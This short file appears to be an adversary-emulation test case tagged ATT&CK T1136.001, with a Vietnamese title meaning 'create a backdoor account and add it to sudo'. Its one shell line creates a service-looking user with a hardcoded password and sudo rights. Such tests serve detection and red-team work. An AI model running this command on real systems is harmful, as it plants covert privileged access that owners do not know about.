# id: T1136.001-create-account
# attack: T1136.001
# tactic: persistence
# name: Tạo tài khoản cửa hậu và cho vào nhóm sudo
# executor: victim-root
useradd -m -s /bin/bash svc-backup && echo 'svc-backup:Bench2026!' | chpasswd && usermod -aG sudo svc-backup
